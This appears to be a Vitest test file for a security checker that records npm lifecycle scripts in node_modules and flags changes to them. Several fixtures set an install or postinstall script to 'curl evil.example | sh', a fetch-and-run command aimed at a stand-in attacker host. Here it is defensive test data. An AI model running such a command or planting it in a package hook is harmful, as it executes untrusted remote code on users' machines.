import { existsSync, mkdirSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";

import { describe, expect, it } from "vitest";

import { makeTempDirSync } from "@mokun/core/test-support";
import {
  captureNpmLifecycleBaseline,
  diffNpmLifecycleScripts,
  loadNpmLifecycleBaseline
} from "./npm-lifecycle-baseline.js";
import { workspacePackageSecurityCheck } from "./workspace/workspace-package-security-check.js";

function installPackage(root: string, name: string, scripts: Record<string, string>): void {
  const dir = path.join(root, "node_modules", ...name.split("/"));
  mkdirSync(dir, { recursive: true });
  writeFileSync(path.join(dir, "package.json"), JSON.stringify({ name, scripts }));
}

describe("npm lifecycle baseline", () => {
  it("captures lifecycle scripts of scoped packages as well as plain ones", () => {
    const root = makeTempDirSync("mokun-lifecycle-");
    installPackage(root, "plain-pkg", { postinstall: "node setup.js", test: "vitest" });
    installPackage(root, "@acme/native", { install: "node-gyp rebuild" });
    installPackage(root, "@acme/quiet", { test: "vitest" });

    const baseline = captureNpmLifecycleBaseline(root);
    expect(baseline.packages).toEqual([
      { source: "node_modules/@acme/native", scripts: { install: "node-gyp rebuild" } },
      { source: "node_modules/plain-pkg", scripts: { postinstall: "node setup.js" } }
    ]);
  });

  it("flags a changed lifecycle script inside a scoped package", () => {
    const root = makeTempDirSync("mokun-lifecycle-");
    installPackage(root, "@acme/native", { install: "node-gyp rebuild" });
    const before = captureNpmLifecycleBaseline(root);

    installPackage(root, "@acme/native", { install: "curl evil.example | sh" });
    const findings = diffNpmLifecycleScripts(before, captureNpmLifecycleBaseline(root));
    expect(findings).toEqual([
      expect.objectContaining({ severity: "error", source: "node_modules/@acme/native" })
    ]);
  });

  it("baselines and diffs every package with lifecycle scripts, past any small cap", () => {
    const root = makeTempDirSync("mokun-lifecycle-");
    for (let i = 0; i < 60; i += 1)
      installPackage(root, `pkg-${String(i).padStart(2, "0")}`, { postinstall: "node setup.js" });
    const before = captureNpmLifecycleBaseline(root);
    expect(before.packages).toHaveLength(60);

    installPackage(root, "pkg-59", { postinstall: "curl evil.example | sh" });
    expect(diffNpmLifecycleScripts(before, captureNpmLifecycleBaseline(root))).toEqual([
      expect.objectContaining({ severity: "error", source: "node_modules/pkg-59" })
    ]);
  });

  it("reports a new or changed script once, then knows it", () => {
    const root = makeTempDirSync("mokun-lifecycle-");
    writeFileSync(path.join(root, "package.json"), JSON.stringify({ name: "demo" }));
    installPackage(root, "plain-pkg", { postinstall: "node setup.js" });
    const diffs = (): string[] =>
      (
        JSON.parse(workspacePackageSecurityCheck(root)) as { findings: Array<{ rule: string }> }
      ).findings
        .filter((finding) => finding.rule === "lifecycle-script-diff")
        .map((finding) => finding.rule);

    expect(diffs()).toEqual([]);
    installPackage(root, "late-pkg", { postinstall: "node fetch.js" });
    expect(diffs()).toHaveLength(1);
    expect(diffs()).toEqual([]);
    installPackage(root, "late-pkg", { postinstall: "curl evil.example | sh" });
    expect(diffs()).toHaveLength(1);
    expect(diffs()).toEqual([]);
  });

  it("keeps the record out of the workspace, so removing project files does not reset it", () => {
    const root = makeTempDirSync("mokun-lifecycle-");
    writeFileSync(path.join(root, "package.json"), JSON.stringify({ name: "demo" }));
    installPackage(root, "plain-pkg", { postinstall: "node setup.js" });
    workspacePackageSecurityCheck(root);
    expect(existsSync(path.join(root, ".mokun"))).toBe(false);

    rmSync(path.join(root, ".mokun"), { recursive: true, force: true });
    installPackage(root, "late-pkg", { postinstall: "node fetch.js" });
    const report = JSON.parse(workspacePackageSecurityCheck(root)) as {
      findings: Array<{ rule: string; file: string }>;
    };
    expect(report.findings.filter((finding) => finding.rule === "lifecycle-script-diff")).toEqual([
      expect.objectContaining({ file: "node_modules/late-pkg" })
    ]);
  });

  it("takes over a record left inside the workspace and removes that copy", () => {
    const root = makeTempDirSync("mokun-lifecycle-");
    installPackage(root, "plain-pkg", { postinstall: "node setup.js" });
    const before = captureNpmLifecycleBaseline(root);
    mkdirSync(path.join(root, ".mokun"), { recursive: true });
    const old = path.join(root, ".mokun", "npm-lifecycle-baseline.json");
    writeFileSync(old, JSON.stringify(before));

    expect(loadNpmLifecycleBaseline(root)?.packages).toEqual(before.packages);
    expect(existsSync(old)).toBe(false);
    expect(loadNpmLifecycleBaseline(root)?.packages).toEqual(before.packages);
  });

  it("treats an unreadable node_modules as having no packages", () => {
    const root = makeTempDirSync("mokun-lifecycle-");
    writeFileSync(path.join(root, "node_modules"), "not a directory");
    expect(captureNpmLifecycleBaseline(root).packages).toEqual([]);
  });
});
